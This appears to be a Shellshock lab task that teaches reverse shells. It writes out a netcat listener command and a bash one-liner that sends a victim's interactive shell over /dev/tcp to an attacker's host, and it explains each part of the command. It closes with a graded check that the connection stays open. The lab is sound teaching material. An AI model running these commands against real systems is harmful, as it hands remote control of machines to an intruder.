The Shellshock vulnerability allows attackers to run arbitrary commands on the target machine. In real attacks, instead of hard-coding the command in the attack, attackers often choose to run a shell command, so they can use this shell to run other commands, for as long as the shell program is alive. To achieve this goal, attackers need to run a reverse shell.

A reverse shell is a shell process started on a machine, with its input and output being controlled by somebody from a remote computer. Basically, the shell runs on the victim's machine, but it takes input from the attacker machine and also prints its output on the attacker's machine. A reverse shell gives attackers a convenient way to run commands on a compromised machine. In this task, you need to demonstrate how you can get a reverse shell from the victim using the Shellshock attack.

### Guidelines: Creating a reverse shell

The key idea of a reverse shell is to redirect its standard input, output and error devices to a network connection, so the shell gets its input from the connection, and prints out its output also to the connection. At the other end of the connection is a program run by the attacker. The program simply displays whatever comes from the shell at the other end, and sends whatever is typed by the attacker to the shell, over the network connection.

A commonly used program by attackers is `netcat`, which, if run with the `-l` option, becomes a TCP server that listens for a connection on the specified port. This server program prints out whatever is sent by the client, and sends to the client whatever is typed by the user running the server. In the following experiment, `netcat` (`nc` for short) is used to listen for a connection on port `9090` (let us focus only on the first line).

```
Attacker(10.0.2.6):$ nc -nv -l 9090   <-- Waiting for reverse shell
Listening on 0.0.0.0 9090
Connection received on 10.0.2.5 39452
Server(10.0.2.5):$                    <-- Reverse shell from 10.0.2.5.
Server(10.0.2.5):$ ifconfig
ifconfig
enp0s3: flags=4163<UP,BROADCAST,RUNNING,MULTICAST>  mtu 1500
        inet 10.0.2.5  netmask 255.255.255.0  broadcast 10.0.2.255
        ...
```

The `nc` command blocks, waiting for a connection. We now directly run the following bash program on the Server machine (`10.0.2.5`) to emulate what attackers would run after compromising the server via some attacks. This bash command triggers a TCP connection to the attacker machine's port 9090, and a reverse shell is created. We can see the shell prompt from the above result, indicating that the shell is running on the Server machine. We can type the `ifconfig` command to verify that the IP address is indeed `10.0.2.5`, the one belonging to the Server machine. Here is the bash command:

```
Server(10.0.2.5):$ /bin/bash -i > /dev/tcp/10.0.2.6/9090 0<&1 2>&1
```

The above command represents the one that would normally be executed on a compromised server. It is quite complicated, and here is a detailed explanation:

- `/bin/bash -i`: The option `i` stands for interactive, meaning that the shell must be interactive (must provide a shell prompt).
- `> /dev/tcp/10.0.2.6/9090`: This causes the output device (`stdout`) of the shell to be redirected to the TCP connection to `10.0.2.6`'s port `9090`. In Unix systems, `stdout`'s file descriptor is `1`.
- `0<&1`: File descriptor `0` represents the standard input device (`stdin`). This option tells the system to use the standard output device as the standard input device. Since `stdout` is already redirected to the TCP connection, this basically indicates that the shell program gets its input from the same TCP connection.
- `2>&1`: File descriptor `2` represents the standard error `stderr`. This causes the error output to be redirected to `stdout`, which is the TCP connection.

In summary, the command `/bin/bash -i > /dev/tcp/10.0.2.6/9090 0<&1 2>&1` starts a `bash` shell on the server machine, with its input coming from a TCP connection, and output going to the same TCP connection. In our experiment, when the `bash` shell command is executed on `10.0.2.5`, it connects back to the `netcat` process started on `10.0.2.6`. This is confirmed via the `Connection from 10.0.2.5 ...` message displayed by `netcat`.

> **Note:** in this lab the attacker is this machine, `10.9.0.1`, and the server is `10.9.0.5`, where the example above has `10.0.2.6` and `10.0.2.5`. Run `nc -nv -l 9090` in the second terminal tab, `seed@VM (2)`.

> **Check:** the Check passes while a process of the web server's user has a TCP connection open to `10.9.0.1`, port 9090. Keep the reverse shell open while you press Check.
